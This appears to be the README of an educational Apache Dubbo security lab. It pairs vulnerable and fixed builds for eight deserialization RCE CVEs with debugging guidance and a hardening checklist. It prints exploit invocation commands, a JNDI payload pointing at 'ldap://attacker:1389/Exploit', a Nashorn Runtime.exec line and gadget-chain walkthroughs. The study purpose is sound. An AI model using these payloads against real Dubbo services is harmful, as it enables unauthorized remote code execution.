# Apache Dubbo 安全漏洞全方位复现环境

> **仅限教育目的** — 请勿对未授权的系统使用本项目中的任何代码。

## 项目概述

本项目是一个生产环境级别的 Apache Dubbo 安全漏洞全方位复现环境，覆盖了 Dubbo 历史上所有关键 RCE 漏洞（8 个 CVE）以及注册中心、协议、服务治理三大类安全风险。每个漏洞都提供**漏洞版本**和**修复版本**的对比，配有根因分析、分步复现指南和修复验证。

### 为什么 Dubbo 的漏洞特别危险？

1. **Dubbo 是 RPC 框架** — Provider 天然暴露在网络中，接受任意消费者的调用
2. **默认无认证** — 消费者和提供者之间没有任何认证机制
3. **默认无 TLS** — 所有通信都是明文，可被嗅探
4. **类路径复杂** — Provider 通常依赖大量第三方库（反序列化 gadget 链丰富）
5. **注册中心暴露** — ZooKeeper/Nacos 常默认无认证，服务发现毫无门槛
6. **多协议暴露攻击面** — Dubbo、HTTP、REST、gRPC 每种协议都可能成为反序列化入口

---

## 漏洞覆盖全景

### 反序列化 RCE 类（8 个 CVE）

| CVE 编号 | 漏洞名称 | CVSS | 影响版本 | 修复版本 | 利用协议 |
|---------|---------|------|---------|---------|---------|
| CVE-2019-17564 | HTTP 协议反序列化 | 9.8 | 2.7.0~2.7.2 | 2.7.3 | HTTP |
| CVE-2020-1948 | Hessian2 反序列化 | 9.8 | 2.7.0~2.7.6 | 2.7.7 | Dubbo/Hessian2 |
| CVE-2021-25641 | Kryo 序列化 RCE | 9.8 | 2.7.0~2.7.8 | 2.7.10 | Dubbo/Kryo |
| CVE-2021-30179 | Generic Filter RCE | 9.8 | 2.7.0~2.7.8 | 2.7.9 | Dubbo |
| CVE-2021-30180 | 标签路由 YAML RCE | 9.8 | 2.7.0~2.7.8 | 2.7.9 | 配置中心 |
| CVE-2021-30181 | 脚本路由 Nashorn RCE | 9.8 | 2.7.0~2.7.8 | 2.7.9 | 配置中心 |
| CVE-2021-43297 | 反序列化黑名单绕过 | 9.8 | 2.7.0~2.7.14 | 2.7.15 | Dubbo/Hessian2 |
| CVE-2023-23638 | GenericService 反序列化 | 9.8 | 3.0.0~3.0.10 | 3.0.11 | Dubbo |

### 非 CVE 安全场景（3 大类）

| 类别 | 攻击场景 | 危害 |
|------|---------|------|
| **注册中心安全** | ZK/Nacos 无认证 → 枚举服务、注册恶意 Provider | 流量劫持、数据窃取 |
| **协议安全** | 无认证、无 TLS、Telnet 无认证命令执行 | 信息泄露、拒绝服务 |
| **治理滥用** | 泛化调用、服务发现投毒、路由规则注入 | 越权访问、流量劫持 |

---

## 项目架构

```
Dubbo/
├── pom.xml                       # 根 POM（多模块聚合）
├── README.md                     # 本文件
│
├── docker/                       # Docker 基础设施
│   ├── docker-compose.yml       # 一键启动 ZK + Nacos + Admin + 回调服务器
│   ├── zookeeper/zoo.cfg        # 无认证 ZK 配置
│   ├── nacos/application.properties  # 无认证 Nacos 配置
│   └── attacker/                # 攻击者回调服务器
│       ├── Dockerfile
│       └── rogue-server.py      # HTTP + DNS 回调监听
│
├── docs/                         # 13 份详细文档
│   ├── OVERVIEW.md              # 总览
│   ├── QUICKSTART.md            # 5 分钟快速开始
│   ├── CVE-2019-17564.md ~ CVE-2023-23638.md  # 每个 CVE 的详细分析
│   ├── REGISTRY-SECURITY.md     # 注册中心安全
│   ├── PROTOCOL-SECURITY.md     # 协议安全
│   └── GOVERNANCE-ABUSE.md     # 服务治理滥用
│
├── common/                       # 公共模块（API、Model、Gadget 链）
│   └── src/main/java/org/dubbo/sec/lab/common/
│       ├── api/                  # GreetingService, UserService, OrderService
│       ├── model/                # User, Order
│       ├── payload/              # 核心：Gadget 链框架
│       │   ├── GadgetChain.java  # Gadget 链接口
│       │   ├── GadgetSelector.java  # 自动选择可用链
│       │   ├── CommonsCollections5.java  # BadAttributeValueExpException 链
│       │   ├── CommonsCollections6.java  # HashMap 链（最稳定）
│       │   ├── CommonsCollections7.java  # Hashtable 链
│       │   ├── Jdk7u21.java     # 纯 JDK 链
│       │   ├── RomeGadget.java  # Rome 链（Hessian2 专用）
│       │   ├── ExploitConfig.java  # 利用参数配置
│       │   └── Utils.java       # 序列化工具
│       ├── net/CallbackServer.java  # HTTP 回调服务器（盲 RCE 验证）
│       └── registry/ZKHelper.java   # ZooKeeper 操作工具
│
├── CVE-2019-17564/               # 8 个 CVE 模块，每个含 vuln/fixed/exploit
├── CVE-2020-1948/
├── CVE-2021-25641/
├── CVE-2021-30179/
├── CVE-2021-30180/
├── CVE-2021-30181/
├── CVE-2021-43297/
├── CVE-2023-23638/
├── scenario-registry/            # 注册中心安全场景
├── scenario-protocol/            # 协议安全场景
└── scenario-governance/          # 治理滥用场景
```

---

## 快速开始

### 1. 环境要求

- **JDK 8**（必须 — 所有 Dubbo 2.7.x / 3.0.x 均依赖 JDK 8）
- **Maven 3.6+**
- **Docker + Docker Compose**

### 2. 启动基础设施

```bash
cd docker
docker-compose up -d
```

验证各服务是否就绪：
```bash
# ZooKeeper 端口 2181（无认证）
echo ruok | nc localhost 2181
# 返回: imok

# Nacos 端口 8848（无认证）
curl http://localhost:8848/nacos/v1/console/health/readiness

# Dubbo Admin 端口 38080（默认账号 root/root）
curl http://localhost:38080
```

### 3. 构建公共模块

```bash
cd ..
mvn -pl common clean install -DskipTests
```

### 4. 复现一个 CVE（以 CVE-2020-1948 为例）

```bash
# 构建漏洞版本的 Provider
mvn -pl CVE-2020-1948/vuln,CVE-2020-1948/exploit clean package -DskipTests

# 终端 1：启动有漏洞的 Provider（Dubbo 2.7.6 + Rome gadget）
java -jar CVE-2020-1948/vuln/target/cve-2020-1948-vuln.jar

# 终端 2：运行漏洞利用
java -jar CVE-2020-1948/exploit/target/cve-2020-1948-exploit.jar \
  --target localhost --port 20880 \
  --command "touch /tmp/CVE-2020-1948-EXPLOITED"

# 验证：检查目标机器上是否创建了 /tmp/CVE-2020-1948-EXPLOITED
```

### 5. 对比修复版本

```bash
# 构建修复版本的 Provider（Dubbo 2.7.7）
mvn -pl CVE-2020-1948/fixed clean package -DskipTests

# 启动修复版本（不同端口避免冲突）
java -jar CVE-2020-1948/fixed/target/cve-2020-1948-fixed.jar

# 再次运行利用 → 应该失败
java -jar CVE-2020-1948/exploit/target/cve-2020-1948-exploit.jar \
  --target localhost --port 20881

# 观察：利用失败，Provider 拒绝反序列化
```

### 各模块端口分配

| 模块 | 漏洞版本端口 | 修复版本端口 |
|------|------------|------------|
| CVE-2019-17564 (HTTP) | 8080 | 8082 |
| CVE-2020-1948 (Hessian2) | 20880 | 20881 |
| CVE-2021-25641 (Kryo) | 20882 | 20883 |
| CVE-2021-30179 (GenericFilter) | 20884 | 20885 |
| CVE-2021-30180 (TagRouter) | 20886 | 20887 |
| CVE-2021-30181 (ScriptRouter) | 20888 | 20889 |
| CVE-2021-43297 (Bypass) | 20890 | 20891 |
| CVE-2023-23638 (GenericService) | 20892 | 20893 |

---

## 如何跟踪 Dubbo 源代码进行漏洞分析

这是本项目的核心价值——不只是运行利用脚本，而是**深入理解每个漏洞的根因**。

### 第一步：获取 Dubbo 源代码

```bash
# 克隆 Apache Dubbo 官方仓库
git clone https://github.com/apache/dubbo.git
cd dubbo

# 切换到你要分析的漏洞版本
# 例如分析 CVE-2020-1948 的漏洞版本 Dubbo 2.7.6：
git checkout dubbo-2.7.6

# 或者分析修复版本 Dubbo 2.7.7：
git checkout dubbo-2.7.7
```

### 第二步：在 IDEA 中设置源码调试环境

**方案 A：将 Dubbo 源码作为模块引入（推荐）**

1. 将本项目 `Dubbo/` 用 IDEA 打开
2. `File → New → Module from Existing Sources` → 选择克隆的 dubbo 源码目录
3. 在 CVE 模块的 `pom.xml` 中，将 Dubbo 依赖改为对本模块的引用：

```xml
<!-- 原依赖方式（使用 Maven 仓库的编译好的 jar） -->
<dependency>
    <groupId>org.apache.dubbo</groupId>
    <artifactId>dubbo</artifactId>
    <version>2.7.6</version>
</dependency>

<!-- 改为源码模块引用（可以断点调试 Dubbo 内部代码） -->
<!-- 如果你想跟踪源码，注释掉上面的依赖，使用模块依赖 -->
```

**方案 B：使用 Maven 下载源码（简单但只能阅读，不能修改）**

在 IDEA 中，对任意 Dubbo 类按 `Ctrl+B`（或 `Cmd+B`）会自动下载并反编译源码。你也可以手动下载：

```bash
mvn dependency:sources -DincludeArtifactIds=dubbo
```

### 第三步：每个 CVE 的关键跟踪路径

以下列出了**当你调试每个漏洞时，应该在 Dubbo 源码中下断点的关键位置**：

---

#### CVE-2019-17564 — HTTP 协议反序列化

**Dubbo 源码关键类路径：**

```
dubbo-remoting/dubbo-remoting-http/src/main/java/org/apache/dubbo/remoting/http/
├── DispatcherServlet.java          ← HTTP 请求入口
├── handler/HttpProtocol.java       ← 内部 HTTP 协议处理器
└── servlet/HttpInvokerServiceExporter.java  ← 反序列化发生点
```

**源码跟踪路径（从请求到反序列化）：**

```
1. DispatcherServlet.service(request, response)       ← [下断点] HTTP 请求到达
   ↓
2. HttpProtocol$InternalHandler.handle(request, response)
   ↓
3. 使用 Spring 的 HttpInvokerServiceExporter 处理
   ↓
4. RemoteInvocationSerializingExporter.readRemoteInvocation(ois)
   ↓
5. ois.readObject()                                   ← [下断点] 反序列化触发点，无任何类型校验！
```

**如果你要调试这个漏洞：**
1. 在 `DispatcherServlet.java` 的 `service()` 方法打断点，观察请求体
2. 跟踪到 `readRemoteInvocation()`，查看 `ObjectInputStream` 如何读取攻击载荷
3. 对比修复版本（2.7.3）中新增的类型检查逻辑

---

#### CVE-2020-1948 — Hessian2 反序列化（最重要）

**Dubbo 源码关键类路径：**

```
dubbo-remoting/dubbo-remoting-api/src/main/java/org/apache/dubbo/remoting/
├── transport/DispatcherServlet.java                 ← 网络层调度
└── exchange/support/header/HeaderExchangeHandler.java  ← 请求处理

dubbo-rpc/dubbo-rpc-dubbo/src/main/java/org/apache/dubbo/rpc/protocol/dubbo/
├── DubboProtocol.java                               ← Dubbo 协议核心
├── DubboCodec.java                                  ← 编解码（Hessian2 序列化入口）
└── DecodeableRpcInvocation.java                     ← 反序列化 RpcInvocation

dubbo-serialization/dubbo-serialization-hessian2/
└── Hessian2ObjectInput.java                         ← Hessian2 反序列化包装
```

**源码跟踪路径（从 Dubbo 协议字节流到 RCE）：**

```
1. DubboCodec.decodeBody(channel, buffer)             ← [下断点] 接收 Dubbo 协议数据包
   ↓ 解析 16 字节 Dubbo 协议头（魔数 0xdabb、序列化 ID=2 表示 Hessian2）
   ↓
2. new DecodeableRpcInvocation(channel, input, header)
   ↓
3. DecodeableRpcInvocation.decode()                   ← [下断点] 开始反序列化 RPC 调用
   ↓
4. Hessian2ObjectInput.readObject()                   ← [下断点] 调用 Hessian2 反序列化
   ↓ 注意：Hessian2 的 MapDeserializer 可以实例化任意实现了 Map 接口的类
   ↓
5. Hessian2 反序列化 HashMap，调用 HashMap.put()
   ↓
6. put() 过程中调用 key.equals() / key.hashCode()
   ↓
7. 如果 key 是精心构造的 TiedMapEntry，触发 LazyMap.get()
   ↓
8. ChainedTransformer.transform() → Runtime.exec()   ← RCE
```

**调试此漏洞时的关键观察点：**
- **DubboCodec.decodeBody()**：观察 16 字节 Dubbo 协议头的解析，特别是第 3 个字节（序列化类型标志）
- **DecodeableRpcInvocation.decode()**：观察 Hessian2 如何逐字段反序列化 RPC 调用（dubboVersion → path → version → methodName → parameterTypes → arguments）
- **Hessian2ObjectInput.readObject()**：关键！观察 Hessian2 的 `MapDeserializer` 如何实例化 HashMap 并在 `put()` 阶段触发 gadget 链
- 对比修复版本中新增的 `SecurityCheck` 类和 `serialize-blacklist.properties` 黑名单机制

---

#### CVE-2021-25641 — Kryo/FST 序列化 RCE

**关键源码路径：**

```
dubbo-serialization/dubbo-serialization-kryo/
└── KryoObjectInput.java          ← [下断点] Kryo 反序列化入口

dubbo-serialization/dubbo-serialization-fst/
└── FstObjectInput.java           ← [下断点] FST 反序列化入口
```

Kryo/FST 序列化与 Hessian2 的根本区别在于：它们直接从流中读取类名并实例化，**不做任何类名验证**。

**调试要点：**
- 在 `KryoObjectInput.readObject()` 打断点，观察 Kryo 如何直接从流中读取类名 → `Class.forName()` → 实例化
- 修复版本中添加了 `KryoSerializationSecurityCheck`，在实例化前验证类名是否在白名单中

---

#### CVE-2021-30179 — Generic Filter RCE

**关键源码路径：**

```
dubbo-rpc/dubbo-rpc-api/src/main/java/org/apache/dubbo/rpc/filter/
├── GenericFilter.java            ← [下断点] 泛化调用过滤器
├── GenericImplFilter.java        ← 泛化实现过滤器

dubbo-common/src/main/java/org/apache/dubbo/common/beanutil/
└── JavaBeanAccessor.java         ← 反射调用链的关键类
```

**漏洞链路：**
```
Consumer 发起 generic=true 的调用
  → GenericFilter.invoke()
    → 参数类型转换：将 Map 转为 POJO（调用 JavaBeanAccessor）
      → JavaBeanAccessor.getProperty() → 反射调用 getter
        → 通过精心构造的 getter 链 → Runtime.getRuntime().exec()
```

**调试要点：**
- 在 `GenericFilter` 的 `invoke()` 方法打断点，查看 `inv.getArguments()` 和 `inv.getParameterTypes()`
- 跟踪 `pojoToMap()` / `mapToPojo()` 中的反射调用过程
- 理解 `JavaBeanAccessor` 如何被利用来链式调用危险方法

---

#### CVE-2021-30180 — 标签路由 YAML RCE

**关键源码路径：**

```
dubbo-cluster/src/main/java/org/apache/dubbo/rpc/cluster/router/tag/
├── TagRouter.java                ← 标签路由核心
└── TagRouterRule.java            ← YAML 解析发生点

dubbo-common/src/main/java/org/apache/dubbo/common/utils/
└── YamlUtils.java                ← SnakeYAML 工具类
```

**漏洞链路：**
```
攻击者向 ZK 写入恶意 YAML 路由规则
  → Provider 从 ZK 同步路由规则
    → TagRouterRule 调用 YamlUtils 解析 YAML
      → SnakeYAML 的 Constructor 允许任意类实例化
        → !!javax.sql.rowset.JdbcRowSetImpl
          → dataSourceName = "ldap://attacker:1389/Exploit"
            → JNDI 注入 → 远程类加载 → RCE
```

**调试要点：**
- 在 `TagRouterRule` 的 YAML 解析方法打断点
- 跟踪 SnakeYAML 的 `Constructor` 如何根据 YAML 中的 `!!` 标签实例化类
- 观察 `JdbcRowSetImpl.setDataSourceName()` 被调用后的 JNDI 查找过程

---

#### CVE-2021-30181 — 脚本路由 Nashorn RCE

**关键源码路径：**

```
dubbo-cluster/src/main/java/org/apache/dubbo/rpc/cluster/router/script/
├── ScriptRouter.java             ← [下断点] 脚本路由执行
└── ScriptRouterFactory.java
```

**漏洞链路非常简单：**
```
攻击者向 ZK 写入包含 JavaScript 的路由规则
  → ScriptRouter 从 ZK 读取规则
    → ScriptEngineManager.getEngineByName("javascript")
      → engine.eval(恶意脚本)     ← 直接执行，无沙箱！
        → Java.type("java.lang.Runtime").getRuntime().exec(cmd)
```

**调试要点：**
- 在 `ScriptRouter` 的 `getRouters()` 方法中打断点，观察脚本内容被读取
- 跟踪到 `ScriptEngine.eval()` 调用——没有任何沙箱限制
- 注意：这个漏洞的修复方式是**直接移除整个 ScriptRouter 功能**

---

#### CVE-2021-43297 — 反序列化黑名单绕过

**关键源码路径：**

```
dubbo-common/src/main/java/org/apache/dubbo/common/utils/
├── SerializeSecurityManager.java   ← 反序列化安全管理
├── SerializeCheckStatus.java       ← 检查状态枚举

# 黑名单配置文件
dubbo-common/src/main/resources/security/
└── serialize-blacklist.properties   ← 默认黑名单
```

**绕过原理：**
```
Dubbo 2.7.7~2.7.14 的黑名单检查逻辑：
1. 读取对象时检查类名是否在黑名单中
2. 黑名单包含：Runtime、ProcessBuilder、TemplatesImpl 等
3. 但是 HashMap 不在黑名单中！

攻击载荷结构：
  HashMap {                          ← HashMap 本身不在黑名单 → 通过检查
    TiedMapEntry {                   ← 但 key 引用了黑名单类...
      LazyMap { ChainedTransformer }  ← ...在 HashMap.put() 时才触发
    }
  }

反序列化过程：
  Hessian2 → 读取 HashMap → 黑名单检查通过（HashMap 不在黑名单）
    → HashMap.put(key) → key.hashCode()
      → 此时才触发 TiedMapEntry → LazyMap → ChainedTransformer
      → 黑名单检查时机已过！→ RCE
```

**调试要点（对比 2.7.14 和 2.7.15）：**
- 在 `SerializeSecurityManager` 中添加日志，观察哪些类被检查、哪些被放行
- 在 HashMap 反序列化的 `readObject()` 和 `put()` 之间打断点，观察检查时机
- 对比修复版本中增加的**深度检查逻辑**（反序列化过程中持续检查，而非仅在顶层检查）

---

#### CVE-2023-23638 — GenericService 反序列化

**关键源码路径：**

```
dubbo-rpc/dubbo-rpc-api/src/main/java/org/apache/dubbo/rpc/
├── service/GenericService.java          ← 泛化服务接口
└── proxy/ServiceDescriptor.java         ← 服务描述符（反序列化入口）

dubbo-common/src/main/java/org/apache/dubbo/common/
└── utils/ClassUtils.java               ← 类加载工具
```

**调试要点：**
- 在 `GenericService.$invoke()` 打断点，观察参数中的类名如何被处理
- 跟踪到参数类型的反序列化过程——类名被直接用于 `Class.forName()`
- 修复版本中添加了服务描述符白名单

---

### 第四步：通用调试技巧

**配置 IDEA 远程调试 Dubbo Provider：**

在启动 Provider 的 JVM 参数中添加：
```bash
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=5005 \
  -jar CVE-2020-1948/vuln/target/cve-2020-1948-vuln.jar
```

然后在 IDEA 中创建 `Remote JVM Debug` 配置，连接 `localhost:5005`。

**使用 Arthas 热诊断：**

```bash
# 下载 Arthas
curl -O https://arthas.aliyun.com/arthas-boot.jar

# 附加到 Dubbo Provider 进程
java -jar arthas-boot.jar

# 监控关键方法调用
watch org.apache.dubbo.remoting.exchange.support.header.HeaderExchangeHandler received
watch org.apache.dubbo.common.serialize.hessian2.Hessian2ObjectInput readObject

# 查看反序列化时的调用栈
stack org.apache.dubbo.common.serialize.hessian2.Hessian2ObjectInput readObject
```

---

## 核心 Gadget 链说明

本项目实现了以下 gadget 链用于漏洞复现：

| 链名 | 触发类 | 依赖库 | JDK 兼容性 |
|------|--------|--------|-----------|
| **CommonsCollections5** | BadAttributeValueExpException | commons-collections:3.2.1 | JDK 8 all |
| **CommonsCollections6** | HashMap | commons-collections:3.2.1 | JDK 8 all（最稳定） |
| **CommonsCollections7** | Hashtable | commons-collections:3.2.1 | JDK 8 all |
| **JDK7u21** | LinkedHashSet | 纯 JDK（需 Javassist 生成字节码） | JDK 7/8 |
| **Rome** | ObjectBean | rome:1.0 + Javassist | Hessian2 专用 |

选择逻辑在 `GadgetSelector.selectBest()` 中实现——优先使用 CC6（最可靠的跨 JDK 8 版本链）。

---

## 典型攻击流程

```
                          +------------------+
                          |   ZooKeeper      |
                          |   (无认证)        |
                          +--------+---------+
                                   |
          +----------+             |            +------------------+
          | 攻击者    |-------------+------------| Dubbo Provider   |
          | (Exploit)|             |            | (有漏洞版本)       |
          +----------+             |            | + gadget 库      |
               |                  |            +--------+---------+
               |  1. 连接 ZK(无认证)  |                 |
               |  发现 Provider URL   |                 |
               |  +--------------------->              |
               |                     |                 |
               |  2. 返回 Provider   |                 |
               |     地址信息         |                 |
               |  <---------------------+             |
               |                     |                 |
               |  3. 构造恶意序列化   |                 |
               |     载荷并发送        +---------------->|
               |  (HTTP/Dubbo/Hessian2)|               |
               |                     |                 |
               |                     |  4. 反序列化     |
               |                     |  → Gadget 链触发 |
               |                     |  → RCE          |
               |                     |                 |
               |  5. 回调确认        |                 |
               |  <-------------------------------+  |
               |  (HTTP/DNS 回调)     |                 |
          +----------+              |                 |
          | 回调服务器 |              |                 |
          +----------+              |                 |
```

---

## 运行安全场景

### 注册中心安全
```bash
mvn -pl scenario-registry clean package -DskipTests
java -cp scenario-registry/scenario-registry-test/target/scenario-registry-test.jar \
  org.dubbo.sec.lab.registry.test.RegistrySecurityScenarioRunner
```

### 协议安全
```bash
mvn -pl scenario-protocol clean package -DskipTests
java -cp scenario-protocol/scenario-protocol-test/target/scenario-protocol-test.jar \
  org.dubbo.sec.lab.protocol.test.ProtocolSecurityScenarioRunner
```

### Telnet 无认证命令执行
```bash
java -cp scenario-protocol/telnet-exploit/target/telnet-exploit.jar \
  org.dubbo.sec.lab.protocol.telnet.TelnetProbe localhost 2222
```

---

## 生产环境加固检查清单

- [ ] 升级 Dubbo 到最新稳定版本（消除已知 CVE）
- [ ] 启用 Dubbo Token 认证
- [ ] 启用 Dubbo TLS 加密通信
- [ ] 禁用或防火墙封锁 Telnet 端口 2222
- [ ] 修改 Dubbo Admin 默认密码
- [ ] 启用 ZooKeeper SASL/Digest 认证
- [ ] 启用 Nacos 认证：`nacos.core.auth.enabled=true`
- [ ] 使用网络 ACL 限制 Dubbo 端口（20880 等）的访问
- [ ] 注册中心使用独立网段，不与业务网络混用
- [ ] Provider 类路径上移除不必要的第三方库（减少 gadget 链可用性）
- [ ] 监控 ZooKeeper 中异常的 Provider/Consumer/Router 注册

---

## 清理

```bash
# 停止所有 Docker 服务
cd docker && docker-compose down -v

# 清理编译产物
mvn clean
```

---

## 给开发新手的完整开发思路

> 本章节专门为开发初学者编写。安全研究不只是"跑个脚本"，更是理解软件开发底层原理的最佳途径。每个漏洞背后，都藏着一个值得学习的开发知识点。

### 一、先理解：这个项目在"开发"什么？

这个项目本质上是一个 **Maven 多模块 Java 项目**。作为开发者，你需要先理解它的物理结构（文件夹）和逻辑结构（模块依赖关系）：

```
物理结构（你眼睛看到的）              逻辑结构（编译器/Maven 理解的）
─────────────────────────────       ───────────────────────────────────
Dubbo/                              根模块 (dubbo-security-lab)
├── pom.xml                          ├── 依赖管理：统一控制所有第三方库版本
├── common/                          ├── 公共模块：被所有子模块依赖
├── CVE-2020-1948/                   │   ├── API 接口定义
│   ├── vuln/                        │   ├── Model 数据模型
│   ├── fixed/                       │   ├── Gadget 链（Java 反序列化安全核心知识）
│   └── exploit/                     │   └── 工具类
├── CVE-2019-17564/                  ├── 漏洞场景模块组
│   ├── vuln/                        │   ├── vuln：使用旧版（有漏洞）Dubbo 的 Provider
│   ├── fixed/                       │   ├── fixed：使用新版（已修复）Dubbo 的 Provider
│   └── exploit/                     │   └── exploit：攻击程序（Consumer）
└── scenario-registry/               └── 注册中心/协议/治理安全场景
```

**关键开发知识点——Maven 多模块项目：**

| 概念 | 通俗解释 | 在本项目中的体现 |
|------|---------|----------------|
| **父子模块（parent/child）** | 父 POM 定义公共配置，子模块继承 | `CVE-2020-1948/pom.xml` 的 `<parent>` 指向根 POM |
| **聚合模块（aggregator）** | 一个模块包含多个子模块 | `CVE-2020-1948/` 同时包含 vuln/fixed/exploit 三个模块 |
| **依赖管理（dependencyManagement）** | 在父 POM 声明版本，子模块只需写 groupId:artifactId | 根 POM 统一管理所有 Dubbo 版本号 |
| **模块间依赖** | 子模块可以依赖另一个子模块 | vuln、exploit 都依赖 `common` 模块的 API |

### 二、理解 Java 项目构建的生命周期

每次你运行 `mvn` 命令，Maven 都会经历一系列**生命周期阶段（lifecycle phases）**：

```
mvn clean package -DskipTests
    │     │      │
    │     │      └── 阶段3：package → 编译好的 .class 文件打包成 .jar
    │     │                         （可执行的 fat jar，含所有依赖）
    │     └── 阶段2：package 之前的阶段 →
    │               validate → compile → test → package
    │               compile：将 .java 源码编译成 .class 字节码
    └── 阶段1：clean → 删除上次构建的 target/ 目录
```

**关键开发知识点——classpath（类路径）：**

```bash
# 当你启动一个 Java 程序时，JVM 从哪里找类？
java -jar cve-2020-1948-vuln.jar

# 这个 jar 文件里包含了：
# 1. 你自己写的类（org.dubbo.sec.lab.*）
# 2. 所有依赖的第三方类（打包进了 fat jar）
#    - Apache Dubbo（RPC 框架）
#    - Spring Boot（应用框架）
#    - commons-collections:3.2.1（← 这就是 gadget 链的来源！）
#    - Rome（解析 RSS 的工具库，Hessian2 漏洞的 gadget 链来源）
```

**为什么 classpath 是安全研究的关键？** 反序列化漏洞的利用条件是"类路径上存在可以利用的类"。Provider 的 classpath 上有 commons-collections:3.2.1 → 攻击者就可以使用 CC 链来 RCE。这就是为什么生产环境要"移除不必要的第三方库"。

### 三、Dubbo 的核心开发概念

Dubbo 是一个 **RPC（Remote Procedure Call）框架**。理解它需要先理解这三个核心角色：

```
┌─────────────┐     ┌─────────────────┐     ┌─────────────┐
│  Consumer   │ ←→  │   Registry      │ ←→  │  Provider   │
│  (调用方)    │     │   (ZooKeeper)    │     │  (服务提供方) │
└─────────────┘     └─────────────────┘     └─────────────┘
      │                                              │
      └────────── 直接调用（Dubbo/HTTP 协议） ──────────┘
```

| 角色 | 职责 | 本项目中对应的模块 |
|------|------|------------------|
| **Provider** | 实现业务逻辑，向注册中心注册自己 | `vuln/` 和 `fixed/` 模块 |
| **Consumer** | 从注册中心发现服务，发起 RPC 调用 | `exploit/` 模块（攻击者充当恶意 Consumer） |
| **Registry** | 存储服务地址列表 | Docker 中的 ZooKeeper/Nacos |
| **Protocol** | 定义 Consumer 和 Provider 之间的通信格式 | Dubbo 协议（默认）、HTTP 协议等 |

**关键开发知识点——Dubbo 协议数据包结构：**

```
Dubbo 协议（每个数据包 16 字节头 + 变长 Body）：

 0  1  2  3  4  5  6  7  8  9 10 11 12 13 14 15
┌──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┬──┐
│魔数  │标志 │状态 │  ID  │     Body 长度      │
│dabb │序列化│     │      │                    │
└──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┴──┘

第 3 个字节 = 序列化方式：2=Hessian2, 3=Java, 4=JSON, 8=Kryo, 9=FST
                 ↑
                 如果这个字节是 2，攻击者就会发送 Hessian2 格式的恶意载荷
```

这就是为什么 CVE-2020-1948 只影响 Hessian2 序列化（`flags=2`），而 CVE-2021-25641 影响 Kryo/FST（`flags=8/9`）。

### 四、Java 序列化/反序列化——最大的开发安全知识点

这是本项目的核心知识点，也是 Java 开发者的必修课。

#### 4.1 什么是序列化？

```
对象（内存中）  ──序列化──▶  字节流（可传输/存储）
字节流         ──反序列化──▶  对象（内存中）
```

```java
// 序列化：把 Java 对象变成字节数组
User user = new User("张三", 25);
byte[] bytes = serialize(user);  // → 可以通过网络发送

// 反序列化：把字节数组还原成 Java 对象
User restored = (User) deserialize(bytes);  // ← 这里可能执行攻击者控制的代码！
```

#### 4.2 为什么反序列化危险？

**危险点在于**：`readObject()` 会自动调用对象及其内部对象的构造方法、setter 方法、equals/hashCode 方法。如果攻击者精心构造一个"套娃"对象链，就会在反序列化过程中触发任意代码执行。

```
Java 原生反序列化                      Hessian2 反序列化
══════════════════                    ══════════════════
ObjectInputStream.readObject()        Hessian2Input.readObject()
  │                                     │
  └→ 读取类名                           └→ 读取类型标记
  └→ Class.forName() 加载类              └→ 按字段反序列化
  └→ 分配内存                            └→ 调用对应的 Deserializer
  └→ 通过反射给字段赋值                   └→ HashMap 的 MapDeserializer
  └→ 如果类有 readObject()，调用它        └→ 实例化 HashMap
     └→ 如果 readObject() 调了             └→ put(key, value)
        put()/get()/equals()...              └→ key.equals()/hashCode()
        └→ 可能触发 Gadget 链！                  └→ 触发 Gadget 链！
```

#### 4.3 什么是 Gadget 链？

Gadget（小工具）链是一条从 `readObject()` 到 `Runtime.exec()` 的方法调用链。以本项目的 `CommonsCollections6` 为例：

```
第1步：反序列化 HashMap
  → HashMap.readObject()
    → 对每个 key 调用 putVal() → key.hashCode()
      ↓
第2步：key 是 TiedMapEntry（Map 的子类包装器）
  → TiedMapEntry.hashCode()
    → TiedMapEntry.getValue()
      → this.map.get(this.key)   // this.map 是 LazyMap
      ↓
第3步：LazyMap.get() 调用 factory.transform()
  → factory 是 ChainedTransformer（责任链模式）
  → ChainedTransformer.transform():
      Runtime.class                                   // 获取 Runtime 类
        .getMethod("getRuntime").invoke(null)          // 调用 Runtime.getRuntime()
        .getClass().getMethod("exec").invoke(          // 调用 exec()
          Runtime.getRuntime(), "计算器命令"
        )
                                                      → RCE!
```

**为什么你这个开发者需要理解 Gadget 链？**

1. **它教你 Java 反射机制**：`Class.forName()`, `Method.invoke()`, `Field.setAccessible()` 是 Java 底层 API，框架（Spring、Dubbo）大量使用
2. **它教你设计模式**：`ChainedTransformer` 是责任链模式，`LazyMap` 是装饰器模式——这些都是真实项目中的设计模式
3. **它教你 JVM 类加载机制**：为什么某些类可以被利用？因为它们被加载到了 classpath 上
4. **它教你安全编码原则**：永远不要在反序列化时信任输入数据

### 五、每个 CVE 模块教你什么开发知识

| CVE 模块 | 漏洞类型 | 你学到的开发知识 |
|----------|---------|-----------------|
| **CVE-2019-17564** | HTTP 协议反序列化 | Spring MVC 的 DispatcherServlet 如何处理 HTTP 请求；`ObjectInputStream` 的 readObject() 无类型校验的危险；为什么应该用 JSON/Protobuf 而不是 Java 原生序列化做 HTTP API |
| **CVE-2020-1948** | Hessian2 反序列化 | Dubbo 协议的编解码过程（`DubboCodec.decodeBody()`）；Hessian2 序列化协议的 `MapDeserializer` 机制；HashMap 的 put() 在反序列化中的触发时机 |
| **CVE-2021-25641** | Kryo/FST 序列化 | Kryo 和 FST 是高性能序列化框架，它们的使用方法与安全风险；为什么序列化框架的默认配置通常不安全（允许任意类实例化） |
| **CVE-2021-30179** | Generic Filter RCE | Dubbo 的 Filter 过滤器链机制；泛化调用（GenericService）的工作原理；`JavaBeanAccessor` 的反射调用如何被恶意 getter 方法利用 |
| **CVE-2021-30180** | YAML 反序列化 | YAML 不是"安全的配置格式"；SnakeYAML 的 `!!` 标签可以实例化任意 Java 类；JNDI 注入（`JdbcRowSetImpl` → LDAP 远程类加载） |
| **CVE-2021-30181** | Nashorn 脚本注入 | Java ScriptEngine（Nashorn）可以在 JVM 中执行 JavaScript；没有沙箱的脚本引擎相当于给了攻击者一个交互式 shell；JDK 15+ 已移除 Nashorn |
| **CVE-2021-43297** | 黑名单绕过 | 安全策略中的"检查时机"问题——黑名单只在顶层检查，嵌套对象逃过了检查；纵深防御的重要性 |
